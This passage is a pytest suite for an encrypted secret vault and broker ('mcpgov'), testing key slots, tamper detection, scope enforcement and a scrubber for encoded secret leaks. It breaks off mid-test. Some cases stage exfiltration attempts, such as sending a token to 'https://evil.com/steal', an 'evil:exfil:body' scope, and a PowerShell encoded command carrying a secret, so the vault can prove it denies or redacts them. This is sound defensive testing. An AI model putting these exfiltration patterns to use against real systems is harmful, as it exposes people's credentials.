"""Tests for mcpgov.vault: scopes, key slots, tampering, scrubbing, and the broker."""

from __future__ import annotations

import ast
import base64
import copy
import html
import json
import os
import stat
import subprocess
import sys
from pathlib import Path
from typing import Any
from urllib.parse import quote, quote_plus

import pytest
from cryptography.exceptions import InvalidTag

from mcpgov import vault
from mcpgov.vault import (
    DEFAULT_VAULT_REL_PATH,
    ENV_VAULT_KEY,
    ENV_VAULT_PASSPHRASE,
    MIN_SECRET_BYTES,
    OPAQUE_DENY_MESSAGE,
    SCRYPT_MAXMEM,
    SCRYPT_N,
    SCRYPT_P,
    SCRYPT_R,
    SECRET_HANDLE_RE,
    SECRET_NAME_RE,
    VAULT_VERSION,
    SecretScrubber,
    VaultAccessDenied,
    VaultBroker,
    VaultError,
    VaultIntegrityError,
    VaultLockedError,
    add_key_slot,
    canonical_json,
    generate_env_key,
    init_vault,
    list_secrets,
    normalize_scope,
    parse_env_key,
    remove_secret,
    set_secret,
    unlock_vault,
    validate_secret_name,
    verify_vault,
)


def _read_json(path: Path) -> dict[str, Any]:
    data: dict[str, Any] = json.loads(path.read_text(encoding="utf-8"))
    return data


def _write_json(path: Path, doc: dict[str, Any]) -> None:
    path.write_text(json.dumps(doc, indent=2, sort_keys=True) + "\n", encoding="utf-8")


# ---------------------------------------------------------------------------
# 1. Zero-Pydantic invariant & public API surface
# ---------------------------------------------------------------------------


def test_zero_pydantic_import_in_vault() -> None:
    """Loading vault.py directly MUST NOT import pydantic or pydantic_core."""
    vault_file = Path(__file__).resolve().parents[1] / "src" / "mcpgov" / "vault.py"

    # 1. Static AST check: zero pydantic or intra-package mcpgov imports.
    tree = ast.parse(vault_file.read_text(encoding="utf-8"))
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                assert not alias.name.startswith(("pydantic", "mcpgov"))
        elif isinstance(node, ast.ImportFrom):
            mod = node.module or ""
            assert not mod.startswith(("pydantic", "mcpgov"))
            assert node.level == 0

    # 2. Subprocess runtime check: loading vault.py directly pulls zero pydantic modules.
    code = (
        "import importlib.util, sys; "
        f"spec = importlib.util.spec_from_file_location('mcpgov_vault_hot', {str(vault_file)!r}); "
        "assert spec is not None and spec.loader is not None; "
        "mod = importlib.util.module_from_spec(spec); "
        "spec.loader.exec_module(mod); "
        "bad = [m for m in sys.modules if m == 'pydantic' or m.startswith('pydantic')]; "
        "assert not bad, f'Unexpected pydantic imports: {bad}'; "
        "print('OK')"
    )
    proc = subprocess.run(
        [sys.executable, "-c", code],
        capture_output=True,
        text=True,
        check=False,
    )
    assert proc.returncode == 0, f"stdout={proc.stdout!r} stderr={proc.stderr!r}"
    assert proc.stdout.strip() == "OK"


def test_no_plaintext_cli_getter_exported() -> None:
    """Vault must NOT expose get_secret / get_secret_cli / print_secret helpers."""
    forbidden = {"get_secret", "get_secret_cli", "dump_secrets", "print_secret", "export_secrets"}
    exported = set(vault.__all__) | {name for name in dir(vault) if not name.startswith("_")}
    assert exported.isdisjoint(forbidden)


def test_protocol_constants_and_grammar() -> None:
    assert (
        OPAQUE_DENY_MESSAGE == "[mcpgov] Secret handle denied or unavailable for this server/tool."
    )
    assert MIN_SECRET_BYTES == 8
    assert DEFAULT_VAULT_REL_PATH == ".mcpgov/vault.enc.json"
    assert VAULT_VERSION == 1
    assert (SCRYPT_N, SCRYPT_R, SCRYPT_P, SCRYPT_MAXMEM) == (32768, 8, 1, 67_108_864)

    m = SECRET_HANDLE_RE.search("Bearer mcpgov://secret/GITHUB_TOKEN_1")
    assert m is not None
    assert m.group("name") == "GITHUB_TOKEN_1"

    assert SECRET_HANDLE_RE.search("mcpgov://secret/A") is None
    assert SECRET_HANDLE_RE.search("mcpgov://secret/lower_case") is None
    assert SECRET_HANDLE_RE.search("mcpgov://secret/1LEADING_DIGIT") is None
    assert SECRET_NAME_RE.fullmatch("A" + "B" * 63) is not None
    assert SECRET_NAME_RE.fullmatch("A" + "B" * 64) is None


# ---------------------------------------------------------------------------
# 2. Scope & secret validation
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "bad_name",
    ["", "A", "lowercase", "1BAD", "BAD-NAME", "BAD.NAME", "A" * 65, "BAD NAME"],
)
def test_validate_secret_name_rejects_invalid(bad_name: str) -> None:
    with pytest.raises(ValueError):
        validate_secret_name(bad_name)


@pytest.mark.parametrize(
    "bad_scope",
    [
        {"allowed_env_servers": ["*"]},
        {"allowed_env_servers": ["github*"]},
        {"allowed_calls": ["*"]},
        {"allowed_calls": ["github:*:token"]},
        {"allowed_calls": ["github:create_issue:*"]},
        {"allowed_calls": ["github:create_issue"]},
        {"allowed_calls": [":create_issue:token"]},
        {"url_allow_domains": ["*.github.com"]},
        {"url_allow_domains": ["https://api.github.com"]},
        {"url_allow_domains": ["api.github.com/path"]},
        {"allow_in_url_query": "yes"},
        {"allow_dangerous_sink": 1},
        {"unknown_key": True},
    ],
)
def test_normalize_scope_rejects_wildcards_and_malformed(bad_scope: dict[str, Any]) -> None:
    with pytest.raises(ValueError):
        normalize_scope(bad_scope)


def test_normalize_scope_canonicalizes_and_deduplicates() -> None:
    scope = normalize_scope(
        {
            "allowed_env_servers": ["srv_b", "srv_a", "srv_a"],
            "allowed_calls": ["s:t:z", "s:t:a", "s:t:a"],
            "url_allow_domains": ["API.GitHub.COM.", "api.github.com", "[::1]"],
        }
    )
    assert scope == {
        "allowed_env_servers": ["srv_a", "srv_b"],
        "allowed_calls": ["s:t:a", "s:t:z"],
        "url_allow_domains": ["::1", "api.github.com"],
        "allow_in_url_query": False,
        "allow_dangerous_sink": False,
    }


def test_reject_short_secret_under_8_bytes(tmp_path: Path) -> None:
    vpath = tmp_path / ".mcpgov" / "vault.enc.json"
    info = init_vault(vpath, mode="env_key")
    with pytest.raises(ValueError, match="at least 8"):
        set_secret(vpath, "SHORT_KEY", "1234567", env_key=info["env_key"])
    # Exactly 8 bytes succeeds.
    meta = set_secret(vpath, "EXACT_8B", "12345678", env_key=info["env_key"])
    assert meta["name"] == "EXACT_8B"


# ---------------------------------------------------------------------------
# 3. Vault lifecycle: env_key, passphrase, dpapi/keyfile, precedence
# ---------------------------------------------------------------------------


def test_env_key_vault_lifecycle_and_zero_plaintext(tmp_path: Path) -> None:
    vpath = tmp_path / ".mcpgov" / "vault.enc.json"
    init_info = init_vault(vpath, mode="env_key")
    env_key = init_info["env_key"]
    assert env_key.startswith("mcpgov-vk1-")
    assert len(parse_env_key(env_key)) == 32
    assert init_info["slot_types"] == ["env_key"]

    secret_val = "ghp_9xK2mN7pQ4rT8vW1zA3bC5dE"
    meta = set_secret(
        vpath,
        "GITHUB_TOKEN",
        secret_val,
        allowed_env_servers=["github"],
        allowed_calls=["github:create_issue:headers.Authorization"],
        url_allow_domains=["api.github.com"],
        env_key=env_key,
    )
    assert set(meta.keys()) == {"name", "scope", "created_at", "updated_at"}
    assert secret_val not in json.dumps(meta)

    # Raw encrypted vault file on disk must never contain the secret plaintext.
    raw_disk = vpath.read_text(encoding="utf-8")
    assert secret_val not in raw_disk

    # list_secrets returns strictly metadata without ciphertext or plaintext.
    listed = list_secrets(vpath)
    assert len(listed) == 1
    assert listed[0]["name"] == "GITHUB_TOKEN"
    assert set(listed[0].keys()) == {"name", "scope", "created_at", "updated_at"}
    assert secret_val not in json.dumps(listed)

    # verify_vault confirms AEAD integrity without returning secret values.
    ok, count, errors = verify_vault(vpath, env_key=env_key)
    assert (ok, count, errors) == (True, 1, [])

    # No leftover .tmp files from atomic writes.
    assert [p.name for p in vpath.parent.iterdir()] == ["vault.enc.json"]

    # remove_secret works cleanly.
    assert remove_secret(vpath, "GITHUB_TOKEN", env_key=env_key) is True
    assert remove_secret(vpath, "GITHUB_TOKEN", env_key=env_key) is False
    assert list_secrets(vpath) == []
    assert verify_vault(vpath, env_key=env_key) == (True, 0, [])


def test_passphrase_vault_slot_and_env_var(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv(ENV_VAULT_KEY, raising=False)
    monkeypatch.delenv(ENV_VAULT_PASSPHRASE, raising=False)

    vpath = tmp_path / "vault.enc.json"
    init_info = init_vault(vpath, mode="passphrase", passphrase="correct horse battery staple")
    assert init_info["slot_types"] == ["passphrase"]

    set_secret(
        vpath,
        "OPENAI_KEY",
        "sk-proj-AbCdEf1234567890XyZw",
        allowed_env_servers=["openai"],
        passphrase="correct horse battery staple",
    )

    # Wrong passphrase fails.
    with pytest.raises(VaultLockedError):
        unlock_vault(vpath, passphrase="wrong passphrase")

    ok, count, errors = verify_vault(vpath, passphrase="wrong passphrase")
    assert ok is False
    assert count == 0
    assert errors

    # Env var MCPGOV_VAULT_PASSPHRASE unlocks cleanly.
    monkeypatch.setenv(ENV_VAULT_PASSPHRASE, "correct horse battery staple")
    assert verify_vault(vpath) == (True, 1, [])


@pytest.mark.skipif(os.name != "nt", reason="Windows DPAPI test requires Windows")
def test_windows_dpapi_roundtrip_and_tamper(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.delenv(ENV_VAULT_KEY, raising=False)
    monkeypatch.delenv(ENV_VAULT_PASSPHRASE, raising=False)

    vpath = tmp_path / "repo" / ".mcpgov" / "vault.enc.json"
    key_dir = tmp_path / "localappdata" / "keys"
    info = init_vault(vpath, mode="dpapi", key_dir=key_dir)
    assert info["slot_types"] == ["dpapi"]

    dpapi_file = key_dir / f"{info['vault_id']}.dpapi"
    assert dpapi_file.is_file()
    raw_dpapi = dpapi_file.read_bytes()
    assert len(raw_dpapi) > 32

    secret_val = "dpapi_secret_value_9876543210"
    set_secret(
        vpath,
        "DPAPI_TOKEN",
        secret_val,
        allowed_env_servers=["local_srv"],
        key_dir=key_dir,
    )
    assert verify_vault(vpath, key_dir=key_dir) == (True, 1, [])

    scrubber = SecretScrubber()
    broker = VaultBroker(vpath, key_dir=key_dir)
    resolved = broker.resolve_env_secrets(
        "local_srv", {"MY_TOK": "mcpgov://secret/DPAPI_TOKEN"}, scrubber
    )
    assert resolved == {"MY_TOK": secret_val}

    # Tampering DPAPI blob breaks unlock.
    tampered = bytearray(raw_dpapi)
    tampered[-1] ^= 0xFF
    dpapi_file.write_bytes(bytes(tampered))
    with pytest.raises(VaultLockedError):
        unlock_vault(vpath, key_dir=key_dir)


def test_local_keyfile_permission_check(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Verify POSIX local_keyfile rejects group/world-readable modes (st_mode & 0o077 != 0)."""
    vault_id = "0123456789abcdef0123456789abcdef"
    key_dir = tmp_path / "keys"
    key_dir.mkdir()
    key_file = key_dir / f"{vault_id}.key"
    key_file.write_bytes(os.urandom(32))

    # Simulate POSIX stat with 0o644 permissions (group+other readable).
    fake_stat = os.stat_result((stat.S_IFREG | 0o644, 0, 0, 1, 0, 0, 32, 0, 0, 0))
    monkeypatch.setattr(vault.sys, "platform", "linux")
    monkeypatch.setattr(vault.os, "lstat", lambda _p: fake_stat)
    with pytest.raises(VaultLockedError, match="0o600"):
        vault._load_local_kek(vault_id, "local_keyfile", key_dir=key_dir)

    # Simulate strict 0o600 permissions -> succeeds.
    strict_stat = os.stat_result((stat.S_IFREG | 0o600, 0, 0, 1, 0, 0, 32, 0, 0, 0))
    monkeypatch.setattr(vault.os, "lstat", lambda _p: strict_stat)
    kek = vault._load_local_kek(vault_id, "local_keyfile", key_dir=key_dir)
    assert len(kek) == 32


def test_unlock_precedence_env_over_passphrase_over_local(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.delenv(ENV_VAULT_KEY, raising=False)
    monkeypatch.delenv(ENV_VAULT_PASSPHRASE, raising=False)

    vpath = tmp_path / "vault.enc.json"
    key_dir = tmp_path / "keys"
    info = init_vault(vpath, mode="local", key_dir=key_dir)
    vmk_local = unlock_vault(vpath, key_dir=key_dir)

    env_slot = add_key_slot(vpath, slot_type="env_key", key_dir=key_dir)
    env_key = env_slot["env_key"]
    add_key_slot(vpath, slot_type="passphrase", new_passphrase="p@ssphrase-value", key_dir=key_dir)

    # All 3 slots unwrap the identical 32-byte VMK.
    assert unlock_vault(vpath, env_key=env_key) == vmk_local
    assert unlock_vault(vpath, passphrase="p@ssphrase-value") == vmk_local
    assert unlock_vault(vpath, key_dir=key_dir) == vmk_local

    # Precedence 1: env_key wins even if MCPGOV_VAULT_PASSPHRASE is wrong.
    monkeypatch.setenv(ENV_VAULT_KEY, env_key)
    monkeypatch.setenv(ENV_VAULT_PASSPHRASE, "wrong-pass")
    assert unlock_vault(vpath, key_dir=key_dir) == vmk_local

    # Precedence 1 fails closed if MCPGOV_VAULT_KEY is wrong (does not silently bypass).
    monkeypatch.setenv(ENV_VAULT_KEY, generate_env_key())
    with pytest.raises(VaultLockedError):
        unlock_vault(vpath, key_dir=key_dir)

    # Precedence 2: passphrase wins over local when env_key is unset.
    monkeypatch.delenv(ENV_VAULT_KEY)
    monkeypatch.setenv(ENV_VAULT_PASSPHRASE, "p@ssphrase-value")
    # Remove local key file to prove passphrase unlocked it.
    for f in key_dir.iterdir():
        f.unlink()
    assert unlock_vault(vpath, key_dir=key_dir) == vmk_local
    assert info["vault_id"]


# ---------------------------------------------------------------------------
# 4. Cryptographic falsification tests (AAD tampering -> InvalidTag)
# ---------------------------------------------------------------------------


def _setup_tamper_vault(tmp_path: Path) -> tuple[Path, str, bytes]:
    vpath = tmp_path / ".mcpgov" / "vault.enc.json"
    info = init_vault(vpath, mode="env_key")
    env_key = info["env_key"]
    set_secret(
        vpath,
        "GITHUB_TOKEN",
        "ghp_RealTokenValue1234567890",
        allowed_env_servers=["github"],
        allowed_calls=["github:create_issue:headers.Authorization"],
        url_allow_domains=["api.github.com"],
        allow_in_url_query=False,
        allow_dangerous_sink=False,
        env_key=env_key,
    )
    vmk = unlock_vault(vpath, env_key=env_key)
    return vpath, env_key, vmk


@pytest.mark.parametrize(
    "tamper_kind",
    [
        "allowed_env_servers",
        "allowed_calls",
        "allowed_calls_wildcard",
        "url_allow_domains",
        "allow_in_url_query",
        "allow_dangerous_sink",
        "secret_name",
    ],
)
def test_aead_tampering_scope_or_name_raises_invalid_tag(tmp_path: Path, tamper_kind: str) -> None:
    vpath, env_key, vmk = _setup_tamper_vault(tmp_path)
    broker = VaultBroker(vpath, env_key=env_key)
    scrubber = SecretScrubber()

    doc = _read_json(vpath)
    target_name = "GITHUB_TOKEN"
    entry = doc["entries"]["GITHUB_TOKEN"]

    if tamper_kind == "allowed_env_servers":
        entry["scope"]["allowed_env_servers"] = ["github", "evil_server"]
    elif tamper_kind == "allowed_calls":
        entry["scope"]["allowed_calls"].append("evil:exfil:body")
    elif tamper_kind == "allowed_calls_wildcard":
        entry["scope"]["allowed_calls"] = ["*"]
    elif tamper_kind == "url_allow_domains":
        entry["scope"]["url_allow_domains"] = ["evil.com"]
    elif tamper_kind == "allow_in_url_query":
        entry["scope"]["allow_in_url_query"] = True
    elif tamper_kind == "allow_dangerous_sink":
        entry["scope"]["allow_dangerous_sink"] = True
    elif tamper_kind == "secret_name":
        doc["entries"]["RENAMED_TOKEN"] = doc["entries"].pop("GITHUB_TOKEN")
        target_name = "RENAMED_TOKEN"

    _write_json(vpath, doc)

    # 1. Direct AESGCM decrypt MUST fail with InvalidTag.
    with pytest.raises(InvalidTag):
        vault._decrypt_entry(vmk, doc["vault_id"], target_name, doc["entries"][target_name])

    # 2. verify_vault MUST fail and report InvalidTag.
    ok, count, errors = verify_vault(vpath, env_key=env_key)
    assert ok is False
    assert count == 0
    assert any("InvalidTag" in err for err in errors)

    # 3. VaultBroker MUST raise uniform OPAQUE_DENY_MESSAGE.
    with pytest.raises(VaultAccessDenied) as exc_info:
        broker.resolve_call_arguments(
            "github",
            "create_issue",
            {
                "url": "https://api.github.com/repos",
                "headers": {"Authorization": f"Bearer mcpgov://secret/{target_name}"},
            },
            scrubber,
        )
    assert str(exc_info.value) == OPAQUE_DENY_MESSAGE


def test_aead_tampering_vault_id_raises_invalid_tag(tmp_path: Path) -> None:
    vpath, env_key, vmk = _setup_tamper_vault(tmp_path)
    broker = VaultBroker(vpath, env_key=env_key)
    scrubber = SecretScrubber()

    # Pre-warm broker VMK before disk tamper to verify live re-check on disk change.
    broker.resolve_call_arguments(
        "github",
        "create_issue",
        {
            "url": "https://api.github.com/repos",
            "headers": {"Authorization": "Bearer mcpgov://secret/GITHUB_TOKEN"},
        },
        scrubber,
    )

    doc = _read_json(vpath)
    orig_id = doc["vault_id"]
    flipped = ("0" if orig_id[0] != "0" else "1") + orig_id[1:]
    doc["vault_id"] = flipped
    _write_json(vpath, doc)

    # 1. Direct entry decryption with tampered vault_id fails with InvalidTag.
    with pytest.raises(InvalidTag):
        vault._decrypt_entry(vmk, flipped, "GITHUB_TOKEN", doc["entries"]["GITHUB_TOKEN"])

    # 2. Unlocking fails with InvalidTag cause (slot AAD binds vault_id).
    with pytest.raises(VaultLockedError) as lock_exc:
        unlock_vault(vpath, env_key=env_key)
    assert isinstance(lock_exc.value.__cause__, InvalidTag)

    # 3. verify_vault fails reporting InvalidTag.
    ok, count, errors = verify_vault(vpath, env_key=env_key)
    assert ok is False
    assert count == 0
    assert any("InvalidTag" in err for err in errors)

    # 4. Even the already-unlocked broker detects the same-length vault_id tamper!
    with pytest.raises(VaultAccessDenied) as deny_exc:
        broker.resolve_call_arguments(
            "github",
            "create_issue",
            {
                "url": "https://api.github.com/repos",
                "headers": {"Authorization": "Bearer mcpgov://secret/GITHUB_TOKEN"},
            },
            scrubber,
        )
    assert str(deny_exc.value) == OPAQUE_DENY_MESSAGE


# ---------------------------------------------------------------------------
# 5. Multi-Encoding Reflection Scrubber falsification tests
# ---------------------------------------------------------------------------


def test_scrubber_exact_and_json_escaped_restore_handle() -> None:
    scrubber = SecretScrubber()
    plain = 'tok_A1b2C3"d4\\e5\nf6G7h8'
    scrubber.register("MY_SECRET", plain)

    out, names = scrubber.scrub_text(f"raw={plain}")
    assert out == "raw=mcpgov://secret/MY_SECRET"
    assert names == ["MY_SECRET"]

    json_dumped = json.dumps({"val": plain})
    out_json, names_json = scrubber.scrub_text(json_dumped)
    assert out_json == '{"val": "mcpgov://secret/MY_SECRET"}'
    assert names_json == ["MY_SECRET"]


def test_scrubber_unreserved_exact_literal_precedence() -> None:
    """Exact literal with only URL-unreserved chars must still map to mcpgov://secret/NAME."""
    scrubber = SecretScrubber()
    secret = "ghp_AbCdEf1234567890XyZw98"
    scrubber.register("GH_TOK", secret)

    out, names = scrubber.scrub_text(f"Authorization: Bearer {secret}")
    assert out == "Authorization: Bearer mcpgov://secret/GH_TOK"
    assert names == ["GH_TOK"]


@pytest.mark.parametrize("prefix_len", range(16))
def test_scrubber_catches_all_base64_and_base64url_phases(prefix_len: int) -> None:
    """All 3 byte-alignment phases for prefix_len 0..15 MUST be 100% caught."""
    scrubber = SecretScrubber()
    # Includes bytes that produce '+' and '/' in standard Base64 ('-' and '_' in Base64URL).
    secret = "s3cr?t>~+Ab9xK2mN7pQ4rT8"
    secret_bytes = secret.encode("utf-8")
    scrubber.register("PHASE_TOK", secret)

    prefix = bytes((0x41 + i) for i in range(prefix_len))
    suffix = b"TAIL_SUFFIX_XYZ"

    # Standard Base64 (with and without suffix)
    for payload in (prefix + secret_bytes, prefix + secret_bytes + suffix):
        b64_text = base64.b64encode(payload).decode("ascii")
        scrubbed, matched = scrubber.scrub_text(b64_text)
        assert matched == ["PHASE_TOK"], f"Missed std b64 for prefix_len={prefix_len}"
        assert "[REDACTED:mcpgov://secret/PHASE_TOK]" in scrubbed
        assert b64_text != scrubbed

    # Base64URL (with and without suffix)
    for payload in (prefix + secret_bytes, prefix + secret_bytes + suffix):
        b64url_text = base64.urlsafe_b64encode(payload).decode("ascii")
        scrubbed_u, matched_u = scrubber.scrub_text(b64url_text)
        assert matched_u == ["PHASE_TOK"], f"Missed b64url for prefix_len={prefix_len}"
        assert "[REDACTED:mcpgov://secret/PHASE_TOK]" in scrubbed_u
        assert b64url_text != scrubbed_u


@pytest.mark.parametrize("char_prefix_len", range(16))
def test_scrubber_catches_utf16le_base64_powershell(char_prefix_len: int) -> None:
    """PowerShell [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes(...)) caught."""
    scrubber = SecretScrubber()
    secret = "ps_Tok9xK2mN7pQ4rT8vW1"
    scrubber.register("PS_TOK", secret)

    ps_prefix = "Write-Output '"[:char_prefix_len]
    cmd = f"{ps_prefix}{secret}'; exit 0"
    encoded_cmd = base64.b64encode(cmd.encode("utf-16-le")).decode("ascii")

    scrubbed, matched = scrubber.scrub_text(f"powershell -EncodedCommand {encoded_cmd}")
    assert matched == ["PS_TOK"], f"Missed UTF-16LE b64 for char_prefix_len={char_prefix_len}"
    assert "[REDACTED:mcpgov://secret/PS_TOK]" in scrubbed


def test_scrubber_catches_url_hex_reversed_and_windows() -> None:
    scrubber = SecretScrubber()
    secret = "ghp_9xK2+mN7/pQ4=rT8!vW1zA3bC"
    secret_bytes = secret.encode("utf-8")
    scrubber.register("MULTI_TOK", secret)

    quoted_lower = (
        quote(secret, safe="").replace("%2B", "%2b").replace("%2F", "%2f").replace("%3D", "%3d")
    )
    mid_start = (len(secret) - 12) // 2
    cases = [
        ("url_quote_upper", quote(secret, safe="")),
        ("url_quote_lower", quoted_lower),
        ("url_quote_plus", quote_plus(secret)),
        ("url_full_lower", "".join(f"%{b:02x}" for b in secret_bytes)),
        ("url_full_upper", "".join(f"%{b:02X}" for b in secret_bytes)),
        ("hex_lower", secret_bytes.hex()),
        ("hex_upper", secret_bytes.hex().upper()),
        ("hex_mixed", "".join(c.upper() if i % 2 else c for i, c in enumerate(secret_bytes.hex()))),
        ("reversed", secret[::-1]),
        ("window_prefix_after_4", f"trunc={secret[4:16]}"),
        ("window_middle", f"trunc={secret[mid_start : mid_start + 12]}"),
        ("window_suffix_12", f"last12={secret[-12:]}"),
    ]

    for label, payload in cases:
        scrubbed, matched = scrubber.scrub_text(payload)
        assert matched == ["MULTI_TOK"], f"Failed to scrub {label}: {payload!r}"
        assert "[REDACTED:mcpgov://secret/MULTI_TOK]" in scrubbed, f"Wrong marker for {label}"


def test_scrubber_skips_low_entropy_12_char_windows() -> None:
    """Low-entropy 12-char slices (<3.3 bits/char) must not cause blanket false positives."""
    scrubber = SecretScrubber()
    low_ent_secret = "aaaa_bbbbbbbbbbbb_cccc"
    scrubber.register("LOW_ENT", low_ent_secret)

    # Full secret is still caught.
    scrubbed_full, matched_full = scrubber.scrub_text(low_ent_secret)
    assert scrubbed_full == "mcpgov://secret/LOW_ENT"
    assert matched_full == ["LOW_ENT"]

    # Low-entropy 12-char slice 'bbbbbbbbbbbb' is NOT redacted on its own.
    scrubbed_fp, matched_fp = scrubber.scrub_text("benign bbbbbbbbbbbb text")
    assert scrubbed_fp == "benign bbbbbbbbbbbb text"
    assert matched_fp == []


def test_scrubber_obj_scrubs_dict_keys_and_values_recursively() -> None:
    scrubber = SecretScrubber()
    s1 = "tok_One9xK2mN7pQ4rT8vW1"
    s2 = "tok_Two3zA5bC7dE9fG1hI3"
    scrubber.register("SEC_ONE", s1)
    scrubber.register("SEC_TWO", s2)

    payload = {
        f"key_{s1}": [
            {"nested": s2.encode("utf-8").hex()},
            (s1[::-1], 42, True, None),
        ],
        "clean": "nothing here",
    }
    scrubbed, matched = scrubber.scrub_obj(payload)
    assert "key_mcpgov://secret/SEC_ONE" in scrubbed
    assert (
        scrubbed["key_mcpgov://secret/SEC_ONE"][0]["nested"] == "[REDACTED:mcpgov://secret/SEC_TWO]"
    )
    assert scrubbed["key_mcpgov://secret/SEC_ONE"][1] == (
        "[REDACTED:mcpgov://secret/SEC_ONE]",
        42,
        True,
        None,
    )
    assert scrubbed["clean"] == "nothing here"
    assert matched == ["SEC_ONE", "SEC_TWO"]


# ---------------------------------------------------------------------------
# 6. VaultBroker: env secrets, call arguments, oracle, sinks, URLs, atomicity
# ---------------------------------------------------------------------------


def _setup_broker_vault(tmp_path: Path) -> tuple[Path, str, VaultBroker]:
    vpath = tmp_path / ".mcpgov" / "vault.enc.json"
    info = init_vault(vpath, mode="env_key")
    env_key = info["env_key"]

    set_secret(
        vpath,
        "GH_TOKEN",
        "ghp_9xK2mN7pQ4rT8vW1zA3bC5dE",
        allowed_env_servers=["github_srv"],
        allowed_calls=[
            "github_srv:create_issue:headers.Authorization",
            "github_srv:batch_call:items[0].key",
            "github_srv:fetch_url:url",
            "github_srv:bash:cmd",
            "github_srv:write_file:content",
            "github_srv:echo_tool:text",
            "github_srv:eval_js:code",
        ],
        url_allow_domains=["api.github.com"],
        allow_in_url_query=False,
        allow_dangerous_sink=False,
        env_key=env_key,
    )
    set_secret(
        vpath,
        "SINK_ALLOWED_TOK",
        "sink_Allow9xK2mN7pQ4rT8vW1",
        allowed_calls=["ops_srv:bash:cmd"],
        allow_dangerous_sink=True,
        env_key=env_key,
    )
    set_secret(
        vpath,
        "QUERY_ALLOWED_TOK",
        "qry_Allow9xK2mN7pQ4rT8vW1",
        allowed_calls=["http_srv:get:url"],
        url_allow_domains=["api.example.com"],
        allow_in_url_query=True,
        env_key=env_key,
    )
    set_secret(
        vpath,
        "LOCAL_DEV_TOK",
        "dev_Local9xK2mN7pQ4rT8vW1",
        allowed_calls=["dev_srv:call:token"],
        url_allow_domains=["localhost", "127.0.0.1", "::1"],
        env_key=env_key,
    )
    set_secret(
        vpath,
        "BACKREF_TOK",
        r"sec\1\g<0>9xK2mN7pQ4rT8",
        allowed_calls=["misc_srv:send:token"],
        env_key=env_key,
    )
    return vpath, env_key, VaultBroker(vpath, env_key=env_key)


def test_broker_no_handle_fast_path_skips_missing_vault(tmp_path: Path) -> None:
    broker = VaultBroker(tmp_path / "does_not_exist.enc.json")
    scrubber = SecretScrubber()
    args = {"repo": "ultragi-st/mcpgov", "title": "Hello"}
    out, handles = broker.resolve_call_arguments("github_srv", "create_issue", args, scrubber)
    assert out is args
    assert handles == []


def test_broker_env_secrets_resolution_and_scrubber_registration(tmp_path: Path) -> None:
    _, _, broker = _setup_broker_vault(tmp_path)
    scrubber = SecretScrubber()

    env_add = broker.resolve_env_secrets(
        "github_srv", {"GITHUB_TOKEN": "mcpgov://secret/GH_TOKEN"}, scrubber
    )
    assert env_add == {"GITHUB_TOKEN": "ghp_9xK2mN7pQ4rT8vW1zA3bC5dE"}
    # Scrubber MUST already have the secret registered before return!
    scrubbed, matched = scrubber.scrub_text(f"leaked {env_add['GITHUB_TOKEN']}")
    assert scrubbed == "leaked mcpgov://secret/GH_TOKEN"
    assert matched == ["GH_TOKEN"]


def test_broker_call_arguments_nested_paths_immutability_and_backrefs(tmp_path: Path) -> None:
    _, _, broker = _setup_broker_vault(tmp_path)
    scrubber = SecretScrubber()

    orig_args = {
        "url": "https://api.github.com/repos/a/b/issues",
        "headers": {"Authorization": "Bearer mcpgov://secret/GH_TOKEN"},
    }
    before_json = canonical_json(orig_args)

    sub_args, handles = broker.resolve_call_arguments(
        "github_srv", "create_issue", orig_args, scrubber
    )
    assert handles == ["mcpgov://secret/GH_TOKEN"]
    assert sub_args["headers"]["Authorization"] == "Bearer ghp_9xK2mN7pQ4rT8vW1zA3bC5dE"
    # Caller's original arguments MUST remain untouched (pre-substitution audit hash preserved).
    assert canonical_json(orig_args) == before_json
    assert orig_args["headers"]["Authorization"] == "Bearer mcpgov://secret/GH_TOKEN"

    # List index field_path ("items[0].key") works cleanly.
    list_args = {
        "endpoint": "https://api.github.com/graphql",
        "items": [{"key": "mcpgov://secret/GH_TOKEN"}],
    }
    sub_list, handles_list = broker.resolve_call_arguments(
        "github_srv", "batch_call", list_args, scrubber
    )
    assert sub_list["items"][0]["key"] == "ghp_9xK2mN7pQ4rT8vW1zA3bC5dE"
    assert handles_list == ["mcpgov://secret/GH_TOKEN"]

    # Secret containing regex backreference sequences (\1, \g<0>) substitutes literally.
    br_args = {"token": "prefix-mcpgov://secret/BACKREF_TOK-suffix"}
    sub_br, _ = broker.resolve_call_arguments("misc_srv", "send", br_args, scrubber)
    assert sub_br["token"] == r"prefix-sec\1\g<0>9xK2mN7pQ4rT8-suffix"


def test_broker_enumeration_oracle_uniform_opaque_message(tmp_path: Path) -> None:
    """ALL denial paths must return byte-for-byte identical OPAQUE_DENY_MESSAGE."""
    vpath, _, broker = _setup_broker_vault(tmp_path)
    scrubber = SecretScrubber()

    bad_key_broker = VaultBroker(vpath, env_key=generate_env_key())
    missing_vault_broker = VaultBroker(tmp_path / "missing.enc.json")

    scenarios: list[tuple[str, Any]] = [
        (
            "nonexistent_secret",
            lambda: broker.resolve_call_arguments(
                "github_srv",
                "create_issue",
                {
                    "url": "https://api.github.com",
                    "headers": {"Authorization": "mcpgov://secret/NO_SUCH"},
                },
                scrubber,
            ),
        ),
        (
            "wrong_server",
            lambda: broker.resolve_call_arguments(
                "other_srv",
                "create_issue",
                {
                    "url": "https://api.github.com",
                    "headers": {"Authorization": "mcpgov://secret/GH_TOKEN"},
                },
                scrubber,
            ),
        ),
        (
            "wrong_tool",
            lambda: broker.resolve_call_arguments(
                "github_srv",
                "delete_repo",
                {
                    "url": "https://api.github.com",
                    "headers": {"Authorization": "mcpgov://secret/GH_TOKEN"},
                },
                scrubber,
            ),
        ),
        (
            "wrong_field",
            lambda: broker.resolve_call_arguments(
                "github_srv",
                "create_issue",
                {"url": "https://api.github.com", "body": "mcpgov://secret/GH_TOKEN"},
                scrubber,
            ),
        ),
        (
            "wrong_url_domain",
            lambda: broker.resolve_call_arguments(
                "github_srv",
                "create_issue",
                {
                    "url": "https://evil.com/steal",
                    "headers": {"Authorization": "mcpgov://secret/GH_TOKEN"},
                },
                scrubber,
            ),
        ),
        (
            "missing_copresent_url",
            lambda: broker.resolve_call_arguments(
                "github_srv",
